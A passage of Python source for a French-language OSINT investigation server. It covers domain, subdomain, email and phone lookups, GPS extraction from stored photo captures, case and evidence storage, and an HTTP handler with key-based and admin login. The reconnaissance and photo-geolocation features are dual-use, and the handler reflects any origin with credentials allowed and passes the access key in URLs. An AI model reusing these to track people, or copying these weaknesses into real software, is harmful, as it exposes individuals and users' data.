        name = label + "." + domain
        try:
            if _dns_records(name, "A", timeout=4):
                found.append(name)
        except Exception:
            pass
    return found


def _crt_subdomains(domain: str) -> list[str]:
    payload = _osint_fetch("https://crt.sh/?q=" + quote("%." + domain) + "&output=json",
                           timeout=25)
    names = set()
    for row in payload if isinstance(payload, list) else []:
        for value in str(row.get("name_value", "")).splitlines():
            name = value.strip().lower().lstrip("*.").rstrip(".")
            if name == domain or name.endswith("." + domain):
                names.add(name)
    return sorted(names)[:150]


def osint_lookup_domain(raw: str) -> dict:
    """RDAP + DNS via DoH + transparence des certificats, sans requête vers le site."""
    domain = str(raw or "").strip().lower().rstrip(".")
    if not DOMAIN_RE.fullmatch(domain):
        return {"ok": False, "error": "Nom de domaine invalide"}

    def producer() -> dict:
        errors, sources = [], []
        rdap = {}
        try:
            payload = _osint_fetch("https://rdap.org/domain/" + quote(domain), timeout=8)
            if payload.get("errorCode"):
                raise ValueError(str(payload.get("title", "RDAP indisponible")))
            rdap = _rdap_summary(payload)
            sources.append("rdap.org")
        except Exception as exc:
            errors.append("RDAP : " + type(exc).__name__)
        dns = {}
        for rtype in ("A", "AAAA", "MX", "NS", "TXT"):
            try:
                dns[rtype] = _dns_records(domain, rtype)
            except Exception as exc:
                dns[rtype] = []
                errors.append("DNS " + rtype + " : " + type(exc).__name__)
        if any(dns.values()):
            sources.append("dns.google")
        subdomains = []
        try:
            subdomains = _crt_subdomains(domain)
            if subdomains:
                sources.append("crt.sh")
        except Exception as exc:
            errors.append("crt.sh : " + type(exc).__name__)
        if not subdomains:
            subdomains = _common_subdomains(domain)
        return {
            "ok": bool(sources), "domain": domain, "rdap": rdap, "dns": dns,
            "subdomains": subdomains, "sources": sources, "errors": errors,
            "note": "Aucune connexion directe au site analysé n'est effectuée.",
        }

    return osint_cached("domain:" + domain, producer)


def osint_lookup_email(raw: str) -> dict:
    """Validation syntaxique, fournisseur, MX et jetable. Pas de test SMTP."""
    email = str(raw or "").strip().lower()
    if len(email) > 254 or not EMAIL_RE.fullmatch(email):
        return {"ok": False, "error": "Adresse e-mail invalide"}
    domain = email.rsplit("@", 1)[1]
    root = ".".join(domain.split(".")[-2:])
    provider = MAIL_PROVIDERS.get(domain) or MAIL_PROVIDERS.get(root)
    disposable = domain in DISPOSABLE_MAIL_DOMAINS

    def producer() -> dict:
        errors = []
        try:
            mx = _dns_records(domain, "MX")
        except Exception as exc:
            mx, errors = [], ["MX : " + type(exc).__name__]
        try:
            host = _dns_records(domain, "A")
        except Exception as exc:
            host, errors = [], errors + ["A : " + type(exc).__name__]
        try:
            ns = _dns_records(domain, "NS")
        except Exception as exc:
            ns, errors = [], errors + ["NS : " + type(exc).__name__]
        return {
            "ok": True, "email": email, "domain": domain,
            "provider": provider or "fournisseur non répertorié",
            "disposable": disposable, "mx": mx, "hostAnswers": host,
            "dnsConfigured": bool(mx or host or ns),
            "errors": errors,
            "note": "Vérification technique uniquement : aucune connexion SMTP, "
                    "aucune recherche de comptes ni de fuite de données.",
        }

    return osint_cached("email:" + email, producer)


def osint_lookup_phone(raw: str) -> dict:
    """Validation et formatage international via libphonenumber (données locales)."""
    text = str(raw or "").strip()
    if not text or len(text) > 40:
        return {"ok": False, "error": "Numéro invalide"}
    try:
        number = phonenumbers.parse(text, None)
    except phonenumbers.NumberParseException as exc:
        return {"ok": False, "error": "Numéro invalide : " + str(exc.error_type)}
    possible = phonenumbers.is_possible_number(number)
    valid = phonenumbers.is_valid_number(number)
    region = phonenumbers.region_code_for_number(number) or None
    kind = PHONE_TYPES.get(phonenumbers.number_type(number), "Type inconnu")
    carrier = None
    if valid:
        try:
            found = phonenumbers.carrier.name_for_valid_number(number, "en")
            if found and found.lower() != "unknown":
                carrier = found
        except Exception:
            pass
    return {
        "ok": True, "input": text,
        "e164": phonenumbers.format_number(number, phonenumbers.PhoneNumberFormat.E164),
        "international": phonenumbers.format_number(
            number, phonenumbers.PhoneNumberFormat.INTERNATIONAL),
        "national": phonenumbers.format_number(
            number, phonenumbers.PhoneNumberFormat.NATIONAL),
        "countryCode": number.country_code, "region": region,
        "possible": possible, "valid": valid, "type": kind, "carrier": carrier,
        "source": "libphonenumber",
        "note": "Aucune recherche de profils ni de signalements n'est effectuée.",
    }


def _json_safe(value):
    if isinstance(value, (str, int, float, bool)) or value is None:
        return value
    if isinstance(value, bytes):
        return value.decode("utf-8", "replace")[:200]
    if isinstance(value, (list, tuple)):
        return [_json_safe(v) for v in value][:20]
    return str(value)[:300]


def _exif_gps(tags: dict) -> dict:
    gps = {GPS_TAG_NAMES.get(k, k): v for k, v in tags.items()}
    try:
        def dms(ref, values):
            result = (float(values[0]) + float(values[1]) / 60
                      + float(values[2]) / 3600)
            return -result if str(ref).upper() in ("S", "W") else result
        return {
            "lat": round(dms(gps.get(1, "N"), gps[2]), 6),
            "lon": round(dms(gps.get(3, "E"), gps[4]), 6),
            "altitude": _json_safe(gps.get(6)),
        }
    except Exception as exc:
        return {"error": "GPS illisible : " + type(exc).__name__}


def osint_capture_names(prefix: str = "") -> list[str]:
    prefix = safe_session_id(str(prefix or ""))
    if USE_DB:
        try:
            with db_connect() as conn:
                with conn.cursor() as cur:
                    cur.execute(
                        "SELECT name FROM captures WHERE starts_with(name, %s) ORDER BY name",
                        (prefix,)
                    )
                    return [row[0] for row in cur.fetchall()]
        except Exception as exc:
            print(f"[db] impossible de lister les noms de photos : {exc}", file=sys.stderr)
            return []
    return [p.name for p in sorted(CAPTURE_DIR.glob(prefix + "*.jpg"))]


def osint_capture_bytes(name: str) -> bytes | None:
    if not re.fullmatch(r"[A-Za-z0-9_-]+\.jpg", name):
        return None
    if USE_DB:
        return db_get_capture(name)
    target = (CAPTURE_DIR / name).resolve()
    if CAPTURE_DIR not in target.parents or not target.is_file():
        return None
    return target.read_bytes()


def osint_exif(names: list[str]) -> dict:
    results = []
    for name in names[:100]:
        raw = osint_capture_bytes(name)
        if raw is None:
            results.append({"file": name, "error": "photo introuvable"})
            continue
        try:
            with Image.open(io.BytesIO(raw)) as image:
                info = {
                    "file": name, "format": image.format,
                    "width": image.width, "height": image.height,
                }
                for tag_id, value in image.getexif().items():
                    tag = ExifTags.TAGS.get(tag_id, tag_id)
                    if tag == "GPSInfo" and isinstance(value, dict):
                        info["gps"] = _exif_gps(value)
                    elif tag in EXIF_INTEREST:
                        info[tag] = _json_safe(value)
                results.append(info)
        except Exception as exc:
            results.append({"file": name, "error": "lecture impossible : "
                            + type(exc).__name__})
    return {"ok": True, "count": len(results), "images": results}


def _iso_now() -> str:
    return datetime.now(timezone.utc).isoformat()


def _graph_coord(value, fallback: float) -> float:
    """Coordonnee SVG bornee et finie, avec repli sur une disposition auto."""
    try:
        num = float(value)
    except (TypeError, ValueError):
        return fallback
    if num != num or num in (float("inf"), float("-inf")):
        return fallback
    return round(max(0.0, min(2400.0, num)), 1)


def _clean_graph(value: dict | None) -> dict:
    """Normalise un graphe d'enquete avant persistance (tailles bornees)."""
    src = value if isinstance(value, dict) else {}
    nodes, seen = [], set()
    raw_nodes = src.get("nodes")
    for index, raw in enumerate(
            raw_nodes[:GRAPH_MAX_NODES] if isinstance(raw_nodes, list) else []):
        if not isinstance(raw, dict):
            continue
        label = str(raw.get("label", raw.get("name", ""))).strip()[:120]
        if not label:
            continue
        node_id = str(raw.get("id", "")).strip()[:80]
        if not node_id or node_id in seen:
            node_id = "n" + str(index + 1)
            while node_id in seen:
                node_id += "b"
        seen.add(node_id)
        kind = str(raw.get("kind", "entity")).strip().lower()
        if kind not in GRAPH_NODE_TYPES:
            kind = "entity"
        nodes.append({
            "id": node_id, "label": label, "kind": kind,
            "note": str(raw.get("note", ""))[:600],
            "x": _graph_coord(raw.get("x"), 140 + (index % 4) * 180),
            "y": _graph_coord(raw.get("y"), 90 + (index // 4) * 110),
        })
    edges = []
    raw_edges = src.get("edges")
    for raw in (raw_edges[:GRAPH_MAX_EDGES] if isinstance(raw_edges, list) else []):
        if not isinstance(raw, dict):
            continue
        start = str(raw.get("from", "")).strip()[:80]
        end = str(raw.get("to", "")).strip()[:80]
        if not start or not end or start not in seen or end not in seen:
            continue
        edges.append({"from": start, "to": end,
                      "label": str(raw.get("label", ""))[:160]})
    return {
        "title": str(src.get("title", "")).strip()[:120] or "Graphe sans titre",
        "description": str(src.get("description", ""))[:600],
        "nodes": nodes, "edges": edges,
    }


def _graph_dict(row) -> dict:
    created = _json_safe(row.get("created_at")) or _iso_now()
    updated = _json_safe(row.get("updated_at")) or created
    data = row.get("data")
    if isinstance(data, str):
        try:
            data = json.loads(data)
        except Exception:
            data = {}
    return {"id": int(row["id"]), **_clean_graph(data),
            "createdAt": created, "updatedAt": updated}


def _store_load() -> dict:
    try:
        data = json.loads(OSINT_STORE_FILE.read_text(encoding="utf-8"))
        if isinstance(data, dict):
            for key in ("cases", "items", "media", "history", "graphs"):
                data.setdefault(key, [])
            return data
    except Exception:
        pass
    return {"cases": [], "items": [], "media": [], "history": [], "graphs": []}


def _store_save(data: dict) -> None:
    OSINT_STORE_FILE.write_text(json.dumps(data, ensure_ascii=False), encoding="utf-8")


def _case_dict(row) -> dict:
    created = _json_safe(row.get("created_at")) or _iso_now()
    updated = _json_safe(row.get("updated_at")) or created
    data = row.get("data") or {}
    if isinstance(data, str):
        try:
            data = json.loads(data)
        except Exception:
            data = {}
    return {
        "id": int(row["id"]), "title": str(data.get("title", "Dossier sans titre")),
        "description": str(data.get("description", "")),
        "status": str(data.get("status", "open")),
        "createdAt": created, "updatedAt": updated,
    }


def osint_store_action(action: str, payload: dict | None = None) -> dict:
    """CRUD des dossiers, preuves, graphes et historique (Postgres ou fichier)."""
    payload = payload or {}
    case_id = payload.get("caseId", payload.get("id", 0))
    try:
        case_id = int(case_id)
    except (TypeError, ValueError):
        case_id = 0
    graph_id = payload.get("graphId", 0)
    try:
        graph_id = int(graph_id)
    except (TypeError, ValueError):
        graph_id = 0

    if USE_DB:
        try:
            with db_connect() as conn:
                with conn.cursor() as cur:
                    if action == "case_create":
                        data = {
                            "title": str(payload.get("title", "")).strip()[:120]
                                     or "Dossier sans titre",
                            "description": str(payload.get("description", "")).strip()[:4000],
                            "status": str(payload.get("status", "open")).strip()[:30],
                        }
                        cur.execute(
                            "INSERT INTO osint_cases (data) VALUES (%s::jsonb) "
                            "RETURNING id, created_at, updated_at",
                            (json.dumps(data, ensure_ascii=False),)
                        )
                        row = dict(zip(("id", "created_at", "updated_at"), cur.fetchone()))
                        return {"ok": True, "case": _case_dict({**row, "data": data})}

                    if action == "case_list":
                        cur.execute(
                            "SELECT c.id, c.data, c.created_at, c.updated_at, "
                            "(SELECT COUNT(*) FROM osint_case_items i WHERE i.case_id=c.id), "
                            "(SELECT COUNT(*) FROM osint_case_media m WHERE m.case_id=c.id) "
                            "FROM osint_cases c ORDER BY c.updated_at DESC"
                        )
                        cases = []
                        for row in cur.fetchall():
                            item = _case_dict(dict(zip(
                                ("id", "data", "created_at", "updated_at"), row[:4])))
                            item["itemCount"] = int(row[4])
                            item["mediaCount"] = int(row[5])
                            cases.append(item)
                        return {"ok": True, "cases": cases}

                    if action == "case_get":
                        cur.execute("SELECT id, data, created_at, updated_at "
                                    "FROM osint_cases WHERE id = %s", (case_id,))
                        row = cur.fetchone()
                        if not row:
                            return {"ok": False, "error": "Dossier introuvable"}
                        case = _case_dict(dict(zip(
                            ("id", "data", "created_at", "updated_at"), row)))
                        cur.execute("SELECT id, kind, data, created_at "
                                    "FROM osint_case_items WHERE case_id=%s ORDER BY id",
                                    (case_id,))
                        items = []
                        for iid, kind, data, created in cur.fetchall():
                            record = data if isinstance(data, dict) else {}
                            items.append({
                                "id": int(iid), "kind": str(kind),
                                **record, "createdAt": _json_safe(created),
                            })
                        cur.execute("SELECT id, name, content_type, octet_length(data), "
                                    "created_at FROM osint_case_media WHERE case_id=%s "
                                    "ORDER BY id", (case_id,))
                        media = [{
                            "id": int(mid), "name": str(name),
                            "contentType": str(ctype), "size": int(size),
                            "createdAt": _json_safe(created),
                        } for mid, name, ctype, size, created in cur.fetchall()]
                        return {"ok": True, "case": case, "items": items, "media": media}

                    if action == "case_update":
                        patch = {}
                        for key in ("title", "description", "status"):
                            if key in payload:
                                patch[key] = str(payload[key]).strip()[:4000]
                        if not patch or not case_id:
                            return {"ok": False, "error": "Mise à jour vide"}
                        cur.execute(
                            "UPDATE osint_cases SET data = data || %s::jsonb, "
                            "updated_at = now() WHERE id = %s RETURNING id",
                            (json.dumps(patch, ensure_ascii=False), case_id)
                        )
                        if not cur.fetchone():
                            return {"ok": False, "error": "Dossier introuvable"}
                        return {"ok": True}

                    if action == "case_delete":
                        cur.execute("DELETE FROM osint_cases WHERE id = %s", (case_id,))
                        return {"ok": cur.rowcount > 0}

                    if action == "item_add":
                        kind = str(payload.get("kind", ""))
                        content = str(payload.get("content", "")).strip()[:4000]
                        if kind not in ITEM_KINDS or not content or not case_id:
                            return {"ok": False, "error": "Preuve invalide"}
                        record = {
                            "content": content,
                            "at": str(payload.get("at", ""))[:60] or _iso_now(),
                            "source": str(payload.get("source", ""))[:200],
                            "meta": payload.get("meta") if isinstance(
                                payload.get("meta"), dict) else {},
                        }
                        cur.execute(
                            "INSERT INTO osint_case_items (case_id, kind, data) "
                            "VALUES (%s, %s, %s::jsonb) RETURNING id, created_at",
                            (case_id, kind, json.dumps(record, ensure_ascii=False))
                        )
                        iid, created = cur.fetchone()
                        cur.execute("UPDATE osint_cases SET updated_at=now() WHERE id=%s",
                                    (case_id,))
                        return {"ok": True, "item": {"id": int(iid), "kind": kind,
                                                     **record,
                                                     "createdAt": _json_safe(created)}}

                    if action == "item_delete":
                        iid = int(payload.get("itemId", 0) or 0)
                        cur.execute("DELETE FROM osint_case_items "
                                    "WHERE id=%s AND case_id=%s", (iid, case_id))
                        return {"ok": cur.rowcount > 0}

                    if action == "media_add":
                        name = re.sub(r"[^A-Za-z0-9._-]", "_",
                                      str(payload.get("name", "preuve")))[:120]
                        ctype = str(payload.get("contentType", "image/jpeg"))[:80]
                        if ctype not in ("image/jpeg", "image/png", "image/webp",
                                         "application/pdf", "text/plain"):
                            return {"ok": False, "error": "Type de fichier refusé"}
                        try:
                            raw = base64.b64decode(str(payload.get("data", "")),
                                                   validate=True)
                        except (ValueError, binascii.Error):
                            return {"ok": False, "error": "Données invalides"}
                        if not raw or len(raw) > 4_000_000 or not case_id:
                            return {"ok": False, "error": "Fichier trop volumineux"}
                        cur.execute(
                            "INSERT INTO osint_case_media (case_id, name, content_type, data) "
                            "VALUES (%s, %s, %s, %s) RETURNING id, created_at",
                            (case_id, name, ctype, raw)
                        )
                        mid, created = cur.fetchone()
                        cur.execute("UPDATE osint_cases SET updated_at=now() WHERE id=%s",
                                    (case_id,))
                        return {"ok": True, "media": {"id": int(mid), "name": name,
                                                      "contentType": ctype,
                                                      "size": len(raw),
                                                      "createdAt": _json_safe(created)}}

                    if action == "media_delete":
                        mid = int(payload.get("mediaId", 0) or 0)
                        cur.execute("DELETE FROM osint_case_media "
                                    "WHERE id=%s AND case_id=%s", (mid, case_id))
                        return {"ok": cur.rowcount > 0}

                    if action == "history_add":
                        record = {
                            "kind": str(payload.get("kind", "search"))[:40],
                            "query": str(payload.get("query", "")).strip()[:300],
                            "summary": str(payload.get("summary", "")).strip()[:600],
                            "at": _iso_now(),
                        }
                        if not record["query"]:
                            return {"ok": False, "error": "Recherche vide"}
                        cur.execute("INSERT INTO osint_history (data) VALUES (%s::jsonb) "
                                    "RETURNING id", (json.dumps(record),))
                        hid = int(cur.fetchone()[0])
                        cur.execute("DELETE FROM osint_history WHERE id NOT IN "
                                    "(SELECT id FROM osint_history ORDER BY id DESC LIMIT 200)")
                        return {"ok": True, "id": hid}

                    if action == "history_list":
                        cur.execute("SELECT id, data, created_at FROM osint_history "
                                    "ORDER BY id DESC LIMIT 200")
                        return {"ok": True, "history": [{
                            "id": int(hid), **(data if isinstance(data, dict) else {}),
                            "createdAt": _json_safe(created),
                        } for hid, data, created in cur.fetchall()]}

                    if action == "history_clear":
                        cur.execute("DELETE FROM osint_history")
                        return {"ok": True}

                    if action == "graph_list":
                        cur.execute("SELECT id, data, created_at, updated_at "
                                    "FROM osint_graphs ORDER BY updated_at DESC")
                        return {"ok": True, "graphs": [
                            _graph_dict(dict(zip(
                                ("id", "data", "created_at", "updated_at"), row)))
                            for row in cur.fetchall()]}

                    if action == "graph_get":
                        cur.execute("SELECT id, data, created_at, updated_at "
                                    "FROM osint_graphs WHERE id=%s", (graph_id,))
                        row = cur.fetchone()
                        if not row:
                            return {"ok": False, "error": "Graphe introuvable"}
                        return {"ok": True, "graph": _graph_dict(dict(zip(
                            ("id", "data", "created_at", "updated_at"), row)))}

                    if action in ("graph_create", "graph_save"):
                        data = _clean_graph(payload)
                        raw = json.dumps(data, ensure_ascii=False)
                        if graph_id:
                            cur.execute(
                                "UPDATE osint_graphs SET data=%s::jsonb, updated_at=now() "
                                "WHERE id=%s RETURNING id, data, created_at, updated_at",
                                (raw, graph_id))
                            row = cur.fetchone()
                            if not row:
                                return {"ok": False, "error": "Graphe introuvable"}
                        else:
                            cur.execute(
                                "INSERT INTO osint_graphs (data) VALUES (%s::jsonb) "
                                "RETURNING id, data, created_at, updated_at", (raw,))
                            row = cur.fetchone()
                        saved = _graph_dict(dict(zip(
                            ("id", "data", "created_at", "updated_at"), row)))
                        return {"ok": True, "graph": saved}

                    if action == "graph_delete":
                        cur.execute("DELETE FROM osint_graphs WHERE id=%s", (graph_id,))
                        return {"ok": cur.rowcount > 0}
        except Exception as exc:
            print(f"[db] action OSINT {action} impossible : {exc}", file=sys.stderr)
            return {"ok": False, "error": "Stockage indisponible"}

    # --- Mode fichier (développement local, sans Postgres) ---
    with OSINT_STORE_LOCK:
        store = _store_load()
        if action == "case_create":
            record = _case_dict({
                "id": max([c["id"] for c in store["cases"]] or [0]) + 1,
                "data": {
                    "title": str(payload.get("title", "")).strip()[:120]
                             or "Dossier sans titre",
                    "description": str(payload.get("description", "")).strip()[:4000],
                    "status": str(payload.get("status", "open")).strip()[:30],
                },
                "created_at": _iso_now(), "updated_at": _iso_now(),
            })
            store["cases"].append(record)
            _store_save(store)
            return {"ok": True, "case": record}

        if action == "case_list":
            cases = sorted(store["cases"], key=lambda c: c["updatedAt"], reverse=True)
            result = []
            for case in cases:
                item = dict(case)
                item["itemCount"] = sum(1 for i in store["items"]
                                         if i["caseId"] == case["id"])
                item["mediaCount"] = sum(1 for m in store["media"]
                                          if m["caseId"] == case["id"])
                result.append(item)
            return {"ok": True, "cases": result}

        if action == "case_get":
            case = next((c for c in store["cases"] if c["id"] == case_id), None)
            if not case:
                return {"ok": False, "error": "Dossier introuvable"}
            items = [{k: v for k, v in item.items() if k != "data_b64"}
                     for item in store["items"] if item["caseId"] == case_id]
            media = [{k: v for k, v in item.items() if k != "data_b64"}
                     for item in store["media"] if item["caseId"] == case_id]
            return {"ok": True, "case": case, "items": items, "media": media}

        if action == "case_update":
            case = next((c for c in store["cases"] if c["id"] == case_id), None)
            if not case:
                return {"ok": False, "error": "Dossier introuvable"}
            for key in ("title", "description", "status"):
                if key in payload:
                    case[key] = str(payload[key]).strip()[:4000]
            case["updatedAt"] = _iso_now()
            _store_save(store)
            return {"ok": True}

        if action == "case_delete":
            before = len(store["cases"])
            store["cases"] = [c for c in store["cases"] if c["id"] != case_id]
            store["items"] = [i for i in store["items"] if i["caseId"] != case_id]
            store["media"] = [m for m in store["media"] if m["caseId"] != case_id]
            _store_save(store)
            return {"ok": len(store["cases"]) < before}

        if action == "item_add":
            kind = str(payload.get("kind", ""))
            content = str(payload.get("content", "")).strip()[:4000]
            if kind not in ITEM_KINDS or not content or not case_id:
                return {"ok": False, "error": "Preuve invalide"}
            record = {
                "id": max([i["id"] for i in store["items"]] or [0]) + 1,
                "caseId": case_id, "kind": kind, "content": content,
                "at": str(payload.get("at", ""))[:60] or _iso_now(),
                "source": str(payload.get("source", ""))[:200],
                "meta": payload.get("meta") if isinstance(payload.get("meta"), dict) else {},
                "createdAt": _iso_now(),
            }
            store["items"].append(record)
            for case in store["cases"]:
                if case["id"] == case_id:
                    case["updatedAt"] = _iso_now()
            _store_save(store)
            return {"ok": True, "item": record}

        if action == "item_delete":
            iid = int(payload.get("itemId", 0) or 0)
            before = len(store["items"])
            store["items"] = [i for i in store["items"]
                              if not (i["id"] == iid and i["caseId"] == case_id)]
            _store_save(store)
            return {"ok": len(store["items"]) < before}

        if action == "media_add":
            name = re.sub(r"[^A-Za-z0-9._-]", "_",
                          str(payload.get("name", "preuve")))[:120]
            ctype = str(payload.get("contentType", "image/jpeg"))[:80]
            if ctype not in ("image/jpeg", "image/png", "image/webp",
                             "application/pdf", "text/plain"):
                return {"ok": False, "error": "Type de fichier refusé"}
            try:
                raw = base64.b64decode(str(payload.get("data", "")), validate=True)
            except (ValueError, binascii.Error):
                return {"ok": False, "error": "Données invalides"}
            if not raw or len(raw) > 4_000_000 or not case_id:
                return {"ok": False, "error": "Fichier trop volumineux"}
            record = {
                "id": max([m["id"] for m in store["media"]] or [0]) + 1,
                "caseId": case_id, "name": name, "contentType": ctype,
                "size": len(raw), "createdAt": _iso_now(),
                "data_b64": base64.b64encode(raw).decode("ascii"),
            }
            store["media"].append(record)
            for case in store["cases"]:
                if case["id"] == case_id:
                    case["updatedAt"] = _iso_now()
            _store_save(store)
            return {"ok": True, "media": {k: v for k, v in record.items()
                                          if k != "data_b64"}}

        if action == "media_delete":
            mid = int(payload.get("mediaId", 0) or 0)
            before = len(store["media"])
            store["media"] = [m for m in store["media"]
                              if not (m["id"] == mid and m["caseId"] == case_id)]
            _store_save(store)
            return {"ok": len(store["media"]) < before}

        if action == "history_add":
            record = {
                "id": max([h["id"] for h in store["history"]] or [0]) + 1,
                "kind": str(payload.get("kind", "search"))[:40],
                "query": str(payload.get("query", "")).strip()[:300],
                "summary": str(payload.get("summary", "")).strip()[:600],
                "at": _iso_now(), "createdAt": _iso_now(),
            }
            if not record["query"]:
                return {"ok": False, "error": "Recherche vide"}
            store["history"].append(record)
            store["history"] = store["history"][-200:]
            _store_save(store)
            return {"ok": True, "id": record["id"]}

        if action == "history_list":
            return {"ok": True, "history": list(reversed(store["history"][-200:]))}

        if action == "history_clear":
            store["history"] = []
            _store_save(store)
            return {"ok": True}

        if action == "graph_list":
            graphs = sorted(store["graphs"],
                            key=lambda g: g.get("updatedAt", ""), reverse=True)
            return {"ok": True, "graphs": [{
                "id": int(g["id"]), **_clean_graph(g),
                "createdAt": g.get("createdAt", ""),
                "updatedAt": g.get("updatedAt", ""),
            } for g in graphs]}

        if action == "graph_get":
            record = next((g for g in store["graphs"] if g["id"] == graph_id), None)
            if not record:
                return {"ok": False, "error": "Graphe introuvable"}
            return {"ok": True, "graph": {
                "id": int(record["id"]), **_clean_graph(record),
                "createdAt": record.get("createdAt", ""),
                "updatedAt": record.get("updatedAt", ""),
            }}

        if action in ("graph_create", "graph_save"):
            data = _clean_graph(payload)
            existing = next((g for g in store["graphs"]
                             if g["id"] == graph_id), None) if graph_id else None
            now = _iso_now()
            if existing:
                existing.update(data)
                existing["updatedAt"] = now
                record = existing
            else:
                record = {
                    "id": max([g["id"] for g in store["graphs"]] or [0]) + 1,
                    **data, "createdAt": now, "updatedAt": now,
                }
                store["graphs"].append(record)
            _store_save(store)
            return {"ok": True, "graph": {
                "id": int(record["id"]), **_clean_graph(record),
                "createdAt": record["createdAt"], "updatedAt": record["updatedAt"],
            }}

        if action == "graph_delete":
            before = len(store["graphs"])
            store["graphs"] = [g for g in store["graphs"] if g["id"] != graph_id]
            _store_save(store)
            return {"ok": len(store["graphs"]) < before}
    return {"ok": False, "error": "Action inconnue"}


def osint_media_bytes(media_id: int) -> tuple[bytes, str] | None:
    if USE_DB:
        try:
            with db_connect() as conn:
                with conn.cursor() as cur:
                    cur.execute("SELECT data, content_type FROM osint_case_media WHERE id=%s",
                                (media_id,))
                    row = cur.fetchone()
                    return (bytes(row[0]), str(row[1])) if row else None
        except Exception as exc:
            print(f"[db] lecture preuve impossible : {exc}", file=sys.stderr)
            return None
    with OSINT_STORE_LOCK:
        for item in _store_load()["media"]:
            if item.get("id") == media_id:
                try:
                    return (base64.b64decode(item["data_b64"], validate=True),
                            str(item.get("contentType", "application/octet-stream")))
                except Exception:
                    return None
    return None


# ---------------------------------------------------------------------------
# Handler HTTP
# ---------------------------------------------------------------------------

class Handler(BaseHTTPRequestHandler):
    protocol_version = "HTTP/1.1"
    server_version = "Athena/2.0"

    # ---- Helpers de réponse ----

    def _reply(self, status, body=b"", content_type="text/plain; charset=utf-8",
               extra_headers=None):
        self.send_response(status)
        self.send_header("Content-Type", content_type)
        self.send_header("Content-Length", str(len(body)))
        self.send_header("Cache-Control", "no-store")
        self.send_header("X-Content-Type-Options", "nosniff")
        # CORS basique (utile si front séparé un jour).
        self.send_header("Access-Control-Allow-Origin", self.headers.get("Origin", "*") or "*")
        self.send_header("Vary", "Origin")
        for k, v in (extra_headers or {}).items():
            if k.lower() == "set-cookie" and isinstance(v, (list, tuple)):
                for cookie in v:
                    self.send_header(k, cookie)
            else:
                self.send_header(k, v)
        self.end_headers()
        if body:
            self.wfile.write(body)

    def do_OPTIONS(self):
        self.send_response(204)
        self.send_header("Access-Control-Allow-Origin", self.headers.get("Origin", "*") or "*")
        self.send_header("Access-Control-Allow-Methods", "GET, POST, OPTIONS")
        self.send_header("Access-Control-Allow-Headers", "Content-Type")
        self.send_header("Access-Control-Allow-Credentials", "true")
        self.send_header("Content-Length", "0")
        self.end_headers()

    def _json_body(self) -> dict:
        length = int(self.headers.get("Content-Length", 0))
        if length <= 0 or length > 4_000_000:
            raise ValueError("invalid length")
        payload = json.loads(self.rfile.read(length))
        if not isinstance(payload, dict):
            raise ValueError("invalid payload")
        return payload

    def _raw_body(self) -> bytes:
        length = int(self.headers.get("Content-Length", 0))
        if length <= 0 or length > 20_000_000:
            raise ValueError("invalid length")
        return self.rfile.read(length)

    def _json_reply(self, obj, status: int = 200):
        body = json.dumps(obj, ensure_ascii=False).encode("utf-8")
        return self._reply(status, body, "application/json; charset=utf-8")

    # ---- Auth ----

    def _authorized(self, payload: dict | None = None) -> bool:
        cookies = self.headers.get("Cookie", "")
        if "labkey=" + ACCESS_KEY in cookies:
            return True
        query = parse_qs(urlparse(self.path).query)
        if query.get("key", [""])[0] == ACCESS_KEY:
            return True
        if isinstance(payload, dict) and payload.get("key") == ACCESS_KEY:
            return True
        return False

    def _admin_token(self) -> str:
        prefix = "adminsession="
        for part in self.headers.get("Cookie", "").split(";"):
            part = part.strip()
            if part.startswith(prefix):
                return part[len(prefix):]
        return ""

    def _admin_authorized(self) -> bool:
        token = self._admin_token()
        if not token:
            return False
        with ADMIN_SESSIONS_LOCK:
            expiry = ADMIN_SESSIONS.get(token, 0)
            if expiry > time.time():
                return True
            ADMIN_SESSIONS.pop(token, None)
        return False

    def _admin_denied(self):
        return self._reply(
            302, b"", "text/plain; charset=utf-8",
            {"Location": "/login.html?key=" + ACCESS_KEY}
        )

    # ---- SSE ----

    def _stream(self):
        """SSE en mode delta : envoie tout au départ, puis seulement les ajouts."""
        self.send_response(200)
        self.send_header("Content-Type", "text/event-stream; charset=utf-8")
        self.send_header("Cache-Control", "no-cache")
        self.send_header("Connection", "keep-alive")
        self.send_header("X-Accel-Buffering", "no")
        self.end_headers()

        last_count = 0
        try:
            # Snapshot initial complet.
            all_events = read_events()
            last_count = len(all_events)
            self.wfile.write(("data: " + json.dumps(
                {"events": all_events, "revision": last_count},
                ensure_ascii=False) + "\n\n").encode("utf-8"))
            self.wfile.flush()
            # Puis on pousse uniquement les nouveaux événements.
            while True:
                time.sleep(1)
                all_events = read_events()
                current_count = len(all_events)
                if current_count < last_count:
                    # Une suppression a eu lieu : on renvoie un snapshot complet,
                    # sinon les clients garderaient les événements supprimés.
                    self.wfile.write(("data: " + json.dumps(
                        {"events": all_events, "revision": current_count},
                        ensure_ascii=False) + "\n\n").encode("utf-8"))
                    self.wfile.flush()
                    last_count = current_count
                elif current_count > last_count:
                    new_events = all_events[last_count:]
                    last_count = current_count
                    self.wfile.write(("data: " + json.dumps(
                        {"append": new_events, "revision": last_count},
                        ensure_ascii=False) + "\n\n").encode("utf-8"))
                    self.wfile.flush()
        except (BrokenPipeError, ConnectionResetError, TimeoutError, OSError):
            pass

    # ---- POST ----

    def do_POST(self):
        path = self.path.split("?", 1)[0]

        # ========== 1) AUTH ADMIN (ne dépend PAS de labkey) ==========
        if path == "/api/admin/login":
            try:
                payload = self._json_body()
            except Exception:
                return self._reply(400, b'{"ok":false}', "application/json")
            user = str(payload.get("username", ""))
            password = str(payload.get("password", ""))
            if not (hmac.compare_digest(user, ADMIN_USER) and
                    hmac.compare_digest(password, ADMIN_PASSWORD)):
                return self._reply(401, b'{"ok":false}', "application/json")
            token = secrets.token_urlsafe(24)
            with ADMIN_SESSIONS_LOCK:
                ADMIN_SESSIONS[token] = time.time() + ADMIN_SESSION_TTL
            cookie = (
                f"adminsession={token}; HttpOnly; Path=/; "
                f"Max-Age={ADMIN_SESSION_TTL}"
                + COOKIE_SAMESITE + COOKIE_SECURE
            )
            return self._reply(
                200, b'{"ok":true}', "application/json",
                {"Set-Cookie": cookie}
            )

        if path == "/api/admin/logout":
            # Idempotent : même un token expiré peut se déconnecter.
            token = self._admin_token()
            if token:
                with ADMIN_SESSIONS_LOCK:
                    ADMIN_SESSIONS.pop(token, None)
            cookie = (
                "adminsession=; HttpOnly; Path=/; Max-Age=0"
                + COOKIE_SAMESITE + COOKIE_SECURE
            )
            return self._reply(
                200, b'{"ok":true}', "application/json",
                {"Set-Cookie": cookie}
            )

